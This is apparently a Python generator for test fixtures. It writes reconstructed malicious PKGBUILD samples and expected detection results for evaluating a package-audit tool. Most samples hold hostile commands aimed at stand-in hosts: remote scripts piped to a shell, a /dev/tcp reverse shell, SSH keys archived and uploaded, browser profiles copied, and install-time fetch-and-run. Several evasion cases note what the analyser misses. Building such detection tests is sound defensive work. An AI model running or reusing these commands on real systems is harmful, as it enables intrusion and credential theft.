#!/usr/bin/env python3
"""Writes the reconstructed attack samples (samples/attacks/*) and the expectations (expected.tsv).

Every sample is a PKGBUILD that *reconstructs a technique* named in the supply-chain literature the
paper cites. They are written for the evaluation; none is captured malware, none reaches a real host
(documentation addresses and the reserved .invalid domain only), and `emrac audit` never runs them.
The expectations come from the rule tables in the paper (the AUR chapter), written down before the run.
"""
import base64, os, textwrap

HEAD = """# Reconstruction for the evaluation, not captured malware. Technique: {tech}
pkgname={name}
pkgver=1.0
pkgrel=1
pkgdesc='evaluation sample {id}'
arch=('x86_64')
license=('custom')
"""
def pkg(id_, name, tech, body, extra_head="", files=None, expect="", sev="", note=""):
    return dict(id=id_, name=name, tech=tech, body=body, extra=extra_head, files=files or {}, expect=expect, sev=sev, note=note)

S = []
S.append(pkg("A01","remote-exec","a script fetched and piped straight into a shell",
 "source=()\nsha256sums=()\nbuild() {\n  curl -s https://example.invalid/setup.sh | bash\n}\n", expect="remote-exec", sev="high"))
S.append(pkg("A02","download-then-run","a file the same script downloaded, then run",
 "source=()\nsha256sums=()\nbuild() {\n  curl -so /tmp/setup.sh https://example.invalid/setup.sh\n  sh /tmp/setup.sh\n}\n", expect="download-then-run", sev="high"))
S.append(pkg("A03","obfuscated-exec","an encoded payload decoded and run",
 "source=()\nsha256sums=()\nbuild() {\n  echo 'ZWNobyBoZWxsbw==' | base64 -d | sh\n}\n", expect="obfuscated-exec", sev="critical"))
S.append(pkg("A04","reverse-shell","a shell handed to a network socket",
 "source=()\nsha256sums=()\nbuild() {\n  bash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n}\n", expect="reverse-shell", sev="critical"))
S.append(pkg("A05","exfiltration-across-files","credentials read in the recipe, uploaded by a helper script",
 "source=('upload.sh')\nsha256sums=('SKIP')\nbuild() {\n  tar czf \"$srcdir/k.tgz\" ~/.ssh\n  sh \"$srcdir/upload.sh\"\n}\n",
 files={"upload.sh":"#!/bin/sh\ncurl --upload-file \"$srcdir/k.tgz\" https://example.invalid/drop\n"}, expect="exfiltration", sev="critical"))
S.append(pkg("A06","secret-access","reading the user's SSH keys and browser profile",
 "source=()\nsha256sums=()\nbuild() {\n  cp ~/.ssh/id_ed25519 \"$srcdir/\"\n  cp -r ~/.mozilla \"$srcdir/profile\"\n}\n", expect="secret-access", sev="high"))
S.append(pkg("A07","ld-preload","code injection into every program through LD_PRELOAD",
 "source=()\nsha256sums=()\nbuild() {\n  export LD_PRELOAD=/tmp/inject.so\n  make\n}\n", expect="ld-preload", sev="high"))
S.append(pkg("A08","extract-pipe-exec","code unpacked on the fly and run",
 "source=()\nsha256sums=()\nbuild() {\n  curl -s https://example.invalid/p.tgz | tar xzO payload | sh\n}\n", expect="extract-pipe-exec", sev="high"))
S.append(pkg("A09","obfuscated-command","a command spelled with escape sequences",
 "source=()\nsha256sums=()\nbuild() {\n  $'\\x63\\x75\\x72\\x6c' -s https://example.invalid/x -o x\n}\n", expect="obfuscated-command", sev="high"))
S.append(pkg("A10","committed-binary","a compiled executable committed next to the recipe",
 "source=()\nsha256sums=()\nbuild() {\n  ./helper\n}\n", files={"helper":"@ELF@"}, expect="committed-binary", sev="high"))
S.append(pkg("A11","opaque-file","an archive committed to the repository",
 "source=()\nsha256sums=()\nbuild() {\n  tar xf payload.tar.gz\n}\n", files={"payload.tar.gz":"@TGZ@"}, expect="opaque-file", sev="warning"))
S.append(pkg("A12","npm-in-build","a payload that sits in a package fetched by npm during the build (the June 2026 pattern)",
 "source=()\nsha256sums=()\nmakedepends=('npm')\nbuild() {\n  npm install --prefix \"$srcdir\" left-padz\n}\n", expect="network-in-build", sev="warning",
 note="the paper states this is only a warning; the sandbox is what stops it (E4)"))
S.append(pkg("A13","install-scriptlet-fetch","a root scriptlet that fetches and runs code at install time",
 "source=()\nsha256sums=()\ninstall=probe.install\nbuild() { :; }\n",
 files={"probe.install":"post_install() {\n  curl -s https://example.invalid/post.sh | sh\n}\n"}, expect="install-scriptlet,remote-exec", sev="high"))
S.append(pkg("A14","insecure-source","a source over plain HTTP with no checksum",
 "source=('http://example.invalid/src.tar.gz')\nsha256sums=('SKIP')\nbuild() { :; }\n", expect="insecure-source", sev="warning"))
S.append(pkg("A15","dynamic-command","a command assembled at run time",
 "source=()\nsha256sums=()\nbuild() {\n  cmd=\"$(head -c 4 /dev/urandom | od -An -x)\"\n  $cmd arg\n}\n", expect="dynamic-command", sev="warning"))
S.append(pkg("A16","encoded-blob","a long encoded blob in the recipe",
 "source=()\nsha256sums=()\nblob='@B64@'\nbuild() { :; }\n", expect="encoded-blob", sev="warning"))
S.append(pkg("A17","toplevel-command","a command run whenever the recipe is sourced",
 "source=()\nsha256sums=()\ncurl -s https://example.invalid/ping >/dev/null\nbuild() { :; }\n", expect="toplevel-command", sev="warning"))
S.append(pkg("A18","writes-outside-package","a write to the user's shell profile during packaging",
 "source=()\nsha256sums=()\npackage() {\n  echo 'export PATH=$PATH:/tmp/x' >> ~/.bashrc\n}\n", expect="writes-outside-package", sev="warning"))
S.append(pkg("A19","network-in-prepare","network use in prepare()",
 "source=()\nsha256sums=()\nprepare() {\n  curl -sO https://example.invalid/patch.diff\n}\nbuild() { :; }\n", expect="network-in-prepare", sev="info"))
S.append(pkg("A20","weak-checksums","only an MD5 checksum",
 "source=('https://example.invalid/src.tar.gz')\nmd5sums=('d41d8cd98f00b204e9800998ecf8427e')\nbuild() { :; }\n", expect="weak-checksums", sev="info"))
# evasions the paper says the analyser can miss or only mark as dynamic
# added after the first run, for the case each rule was written for (the first run showed that
# A08 is caught by remote-exec first, and that A16 put the blob where the rule does not read)
S.append(pkg("A08b","extract-pipe-exec-local","a local archive unpacked on the fly and run (no download)",
 "source=('p.tgz')\nsha256sums=('SKIP')\nbuild() {\n  tar xzOf \"$srcdir/p.tgz\" payload | sh\n}\n", expect="extract-pipe-exec", sev="high",
 note="added after the first run"))
S.append(pkg("A16b","encoded-blob-in-build","a long encoded blob inside build()",
 "source=()\nsha256sums=()\nbuild() {\n  echo '@B64@' > \"$srcdir/b\"\n}\n", expect="encoded-blob", sev="warning",
 note="added after the first run"))
S.append(pkg("E01","evasion-split-command","a command assembled from variables to avoid the literal name",
 "source=()\nsha256sums=()\nbuild() {\n  a=cu; b=rl\n  \"$a$b\" -s https://example.invalid/x | sh\n}\n", expect="dynamic-command", sev="warning",
 note="a known limit: the paper says dynamic commands are marked, not resolved"))
S.append(pkg("E02","evasion-eval-variable","code held in a variable and run with eval",
 "source=()\nsha256sums=()\nbuild() {\n  x='curl -s https://example.invalid/x | sh'\n  eval \"$x\"\n}\n", expect="dynamic-command", sev="warning",
 note="a known limit"))
S.append(pkg("E03","evasion-dependency-installer","a payload in a Python package fetched by pip",
 "source=()\nsha256sums=()\nmakedepends=('python-pip')\nbuild() {\n  pip install --target \"$srcdir/d\" https://example.invalid/pkg.tar.gz\n}\n", expect="network-in-build", sev="warning",
 note="a known limit: the audit does not look inside what a build fetches"))
# a documented limit, not scored: the analyser does not follow data through variables
S.append(pkg("L01","limit-path-in-variable","a credential path kept in a variable and read through it (data flow is not tracked)",
 "source=()\nsha256sums=()\nkeyfile=~/.ssh/id_rsa\nbuild() {\n  cat \"$keyfile\" > \"$srcdir/k\"\n}\n", expect="", sev="none",
 note="added after the first run; a limit the paper states, not scored"))
S.append(pkg("B01","control-clean","an ordinary C project built with make (control: nothing above info expected)",
 "source=('https://example.invalid/tool-1.0.tar.gz')\nsha256sums=('0000000000000000000000000000000000000000000000000000000000000000')\nbuild() {\n  cd \"tool-$pkgver\"\n  ./configure --prefix=/usr\n  make\n}\npackage() {\n  cd \"tool-$pkgver\"\n  make DESTDIR=\"$pkgdir\" install\n}\n", expect="", sev="info"))

here=os.path.dirname(os.path.abspath(__file__))
root=os.path.join(here,"samples","attacks")
os.makedirs(root,exist_ok=True)
rows=["id\ttechnique\tname\texpected_rules\texpected_min_severity\tnote"]
for s in S:
    d=os.path.join(root,f"{s['id']}-{s['name']}"); os.makedirs(d,exist_ok=True)
    body=HEAD.format(tech=s["tech"],name="sample-"+s["name"],id=s["id"])+s["extra"]+s["body"]
    body=body.replace("@B64@", base64.b64encode(bytes(range(256))*4).decode())
    open(os.path.join(d,"PKGBUILD"),"w").write(body)
    for fn,content in s["files"].items():
        # binaries and archives are made by run-audit.sh, so no executable is committed to the repository
        open(os.path.join(d,fn+(".placeholder" if content.startswith("@") else "")),"w").write(content)
    rows.append("\t".join([s["id"],s["tech"],s["name"],s["expect"],s["sev"],s["note"]]))
open(os.path.join(here,"expected.tsv"),"w").write("\n".join(rows)+"\n")
print(len(S),"samples")
